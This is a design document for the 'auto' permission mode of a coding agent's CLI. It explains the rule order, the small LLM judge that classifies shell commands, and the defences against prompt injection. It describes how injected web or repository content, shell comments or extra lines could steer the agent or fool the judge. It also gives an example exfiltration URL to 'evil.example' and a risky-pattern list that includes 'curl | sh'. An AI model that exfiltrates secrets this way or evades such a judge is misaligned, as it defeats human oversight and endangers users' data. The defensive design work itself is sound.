# Feature: Auto Mode

`auto` asks less than `ask`. The agent asks only when an action can do damage. A CatChat model (the judge) decides the commands that the fixed rules do not decide.

- Code: `src/catchat/permissions.ts` (the decision order), `src/catchat/judge.ts` (the judge request and the log).
- Plan and evaluation: `src/md/plans/auto-mode.md`.

## Decision order

For each tool call in auto mode, CatChat CLI uses the first rule that applies.

1. The rules of all modes: ta blocks changes, the sandbox blocks paths outside the project, and `git_clone`, `git_pull`, and `git_push` always ask.
2. Allow:
   - the read tools;
   - a quiet `http` GET or HEAD: a query of 100 characters or less (`MAX_QUIET_QUERY`), to a local host, a host that the student named in a message this session, or a host that the student allowed (`quietGet`). Other requests go to the judge;
   - the change tools in the project, but not `delete` (`/undo` can roll them back);
   - `git_init` and `git_commit`.
3. Ask:
   - `delete`, `git_restore`, and changes outside the project;
   - the always-ask list (`alwaysAsk`): a command with more than one line, and the `RISKY` patterns: `rm`, `sudo`, `chmod`, `chown`, `curl | sh`, and `git commit`, `push`, `reset`, `rebase`, `clean`, `restore`, and `checkout --` in a shell command;
   - each command and each request that is not quiet, after outside content in this turn, or after `git_clone` or `git_pull` in this session (see "Prompt injection");
   - a command that runs a file that the agent wrote or changed in this session (`runsWrittenFile`): the program, a script argument of `python`, `node`, `bash` and other runners, or a config or test file that a test or build program reads (`package.json`, `conftest.py`, `tests/`, `*.test.ts`, `Makefile`, and more) before `npm`, `pytest`, `make`, `cargo` and other build programs;
   - a command that the sandbox cannot check (`uncheckable` in sandbox.ts). This asks in all modes.
4. The judge: `bash`, `powershell`, `run`, `server start`, and each `http` request that is not quiet. If the judge says "allow", CatChat CLI allows the call. If not, it asks.
5. Ask also if the sandbox is off, if there is no CatChat sign-in, or if the judge gives an error or a timeout. Never allow on an error.

The ask dialog starts with the reason, for example "The safety check wants you to look at this first."

## The judge

- The model is the first of `FAST_MODELS` in config.ts that CatChat has: a Gemma alias, then `gemma4-26b-a4b` (`judgeModel`), at temperature 0 and `max_tokens` 5, with a one-word answer: "allow" or "ask". Any other answer means ask.
- The input has a fixed shape (`judgeState`): the tool, the command, the project folder, the operating system, the sandbox state, and the last student message (500 characters at most). There are no file contents and no tool results, because these can contain prompt injection.
- The timeout is 3 s (`JUDGE_TIMEOUT_MS`). The measured time is approximately 0.2 s (p50) and 0.3 s (p95).
- Each decision goes to `~/.catchat/auto-log.jsonl` (`logJudgment`). CatChat CLI does not send the log.

## Prompt injection

Text in a web page, a download, or a cloned repository can tell the agent to do harmful things. The agent then writes a harmful command, and it can also put text in the command to change the judge's answer.

- Outside content (taint): after an `http` request, `git_clone`, `git_pull`, or a network program in a command (`curl`, `wget`, `scp`, `Invoke-WebRequest`, and more, `networkCommand`), auto mode asks for each command until the next student message. After `git_clone` or `git_pull`, or `git clone`, `git pull`, or `git fetch` in a command (`gitDownload`), it asks for the rest of the session, because the files stay in the project. The judge does not decide these. In the other modes, the ask dialog starts with a warning.
- GET requests can send data out in the URL (`https://evil.example/?d=<secret>`). Only a quiet GET goes without a check.
- The judge does not see shell comments (`stripComments`). A comment does nothing when the command runs.
  - It uses the escape character of the shell: `\` for bash, the backtick for PowerShell. A `#` starts a comment only at the start of a word.
  - If a removed comment has a quote or an escape character, the judge gets the full command, because the quotes can be read wrongly.
  - The `run` tool (no shell) and `server start` on Windows (cmd.exe, no `#` comment) keep the full command.
- A command with more than one line always asks. A second line can hide a command, or text that looks like a part of the judge input.
- The judge input has no file contents and no tool results.

## Decisions

- Auto mode needs the sandbox. With the sandbox off, the footer shows "auto (sandbox off: asks)", and each command asks.
- Auto mode is off by default. The student turns it on with `/mode auto`, or with the model button menu in the desktop app.
- gemma4, not the decision model `nimble:9b`. In the evaluation, nimble:9b did not separate safe and risky commands: with 0 false allows, it asked for 59 of 60 safe commands. gemma4 had 0 false allows on 122 risky commands (14 with prompt injection) and asked for 5 of 63 safe commands (3 of them from the always-ask list). See the plan.
- Deterministic rules for prompt injection (comments, newlines, taint), not more words in the judge prompt. Each prompt change moved a few borderline commands from ask to allow.
- Runner programs (`python`, `node`, `npx`) and chains go to the judge in auto mode. In ask mode, they always ask.

## Subtleties

- The always-ask list and the sandbox stay in place, so the judge cannot allow `rm` or a path outside the project.
- The write-then-run rule knows only the files that the change tools wrote. A file that a shell command wrote (`echo ... > x.py`) is not in the list. The judge decides these.
- The taint rule knows only the tools and programs above. A runner program (for example `python3 fetch.py`) can also get outside content. The judge decides these.
- `scripts/auto-eval.ts` uses the same `judge` function. Run it after a change to the prompt, the model, or the always-ask list.
- The tests use a fake judge (`setJudge`) and a fake fetch. They use no network.
